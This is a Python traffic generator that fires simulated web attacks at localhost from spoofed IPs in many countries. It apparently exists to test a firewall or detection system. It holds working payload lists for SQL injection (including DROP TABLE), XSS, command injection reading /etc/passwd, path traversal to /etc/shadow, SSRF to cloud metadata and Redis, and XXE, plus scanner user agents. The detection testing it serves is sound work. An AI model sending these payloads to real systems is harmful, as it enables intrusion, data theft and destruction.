import requests
import random
import time
import threading
import urllib.parse

# --- CONFIGURATION ---
TARGET = "http://localhost:8000"

# --- 1. EXPANDED GEO SOURCES (15+ Countries) ---
IPS = [
    # North America
    ("8.8.8.8", "USA"), 
    ("24.48.0.1", "Canada"),
    ("187.188.0.1", "Mexico"),
    
    # South America
    ("189.2.0.0", "Brazil"),
    ("190.210.0.1", "Argentina"),
    ("200.29.0.1", "Chile"),

    # Europe
    ("92.205.20.1", "UK"), 
    ("5.135.0.0", "France"), 
    ("141.1.1.1", "Germany"),
    ("2.233.0.1", "Italy"),
    ("194.87.0.50", "Russia"),

    # Asia
    ("49.205.105.1", "India"), 
    ("223.5.5.5", "China"),
    ("202.232.0.1", "Japan"),
    ("1.208.0.1", "South Korea"),
    ("175.136.0.1", "Malaysia"),

    # Oceania
    ("1.1.1.1", "Australia")
]

# --- 2. NORMAL TRAFFIC (Base) ---
NORMAL_PATHS = [
    "/", "/login", "/home", "/contact", "/products?id=10", 
    "/search?q=shoes", "/api/v1/user/profile", "/about-us", 
    "/assets/logo.png", "/dashboard"
]

# --- 3. EXTENSIVE ATTACK VECTORS ---

# A. SQL Injection (SQLi)
SQLI_PAYLOADS = [
    "' OR 1=1 --", 
    "admin' --", 
    "UNION SELECT 1, version(), user() --", 
    "1; DROP TABLE users", 
    "' OR '1'='1",
    "1' ORDER BY 10--",
    "admin' AND (SELECT 1 FROM (SELECT(SLEEP(5)))x)--"  # Blind SQLi
]

# B. Cross-Site Scripting (XSS)
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>", 
    "\"><img src=x onerror=alert(1)>", 
    "<svg/onload=alert(1)>", 
    "javascript:alert(1)", 
    "<body onload=alert(1)>",
    "' onmouseover='alert(1)"
]

# C. Command Injection (RCE)
CMD_INJ_PAYLOADS = [
    "; cat /etc/passwd", 
    "| net user", 
    "& ping -c 10 127.0.0.1", 
    "`whoami`", 
    "$(id)", 
    "; system('cat /etc/passwd')"
]

# D. Path Traversal (LFI)
LFI_PAYLOADS = [
    "../../../../etc/passwd", 
    "..\\..\\..\\windows\\win.ini", 
    "/var/www/html/../../../etc/shadow",
    "....//....//....//etc/passwd", # Bypass filters
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd" # URL Encoded
]

# E. Server-Side Request Forgery (SSRF)
SSRF_PAYLOADS = [
    "http://169.254.169.254/latest/meta-data/",  # AWS Metadata
    "http://localhost:22", 
    "file:///etc/passwd", 
    "gopher://localhost:6379/_flushall"
]

# F. XML External Entity (XXE)
# Sent in POST body usually
XXE_BODY = """
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [ <!ELEMENT foo ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<foo>&xxe;</foo>
"""

# G. Malicious User Agents (Scanners/Bots)
BAD_USER_AGENTS = [
    "Nikto/2.1.0", 
    "sqlmap/1.4.7", 
    "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
    "Go-http-client/1.1", 
    "python-requests/2.25.1", 
    "masscan/1.0"
]

NORMAL_USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1"
]

def generate_request():
    while True:
        ip, country = random.choice(IPS)
        ua = random.choice(NORMAL_USER_AGENTS)
        method = "GET"
        data = None
        
        # 30% Chance of Attack
        if random.random() < 0.3:
            attack_type = random.choice(["sqli", "xss", "cmd", "lfi", "ssrf", "xxe", "bad_ua"])
            
            if attack_type == "sqli":
                path = random.choice(NORMAL_PATHS) + "?q=" + urllib.parse.quote(random.choice(SQLI_PAYLOADS))
            elif attack_type == "xss":
                path = "/search?q=" + urllib.parse.quote(random.choice(XSS_PAYLOADS))
            elif attack_type == "cmd":
                path = "/ping?addr=127.0.0.1" + urllib.parse.quote(random.choice(CMD_INJ_PAYLOADS))
            elif attack_type == "lfi":
                path = "/download?file=" + random.choice(LFI_PAYLOADS)
            elif attack_type == "ssrf":
                path = "/proxy?url=" + random.choice(SSRF_PAYLOADS)
            elif attack_type == "xxe":
                path = "/api/xml"
                method = "POST"
                data = XXE_BODY
            elif attack_type == "bad_ua":
                path = random.choice(NORMAL_PATHS)
                ua = random.choice(BAD_USER_AGENTS)
        
        else:
            # Normal Traffic
            path = random.choice(NORMAL_PATHS)
        
        try:
            requests.request(
                method=method,
                url=f"{TARGET}{path}",
                headers={"X-Forwarded-For": ip, "User-Agent": ua},
                data=data,
                timeout=2
            )
        except:
            pass
        
        # Random Delay for realistic flow
        time.sleep(random.uniform(0.05, 0.3))

print("🚀 Launching Full-Spectrum Attack Simulation (15+ Countries)...")
print(f"🎯 Target: {TARGET}")
print("🔥 Vectors: SQLi, XSS, RCE, LFI, SSRF, XXE, Bad Bots")

# Launch 10 Concurrent Threads
for _ in range(10):
    t = threading.Thread(target=generate_request)
    t.daemon = True
    t.start()

while True:
    time.sleep(1)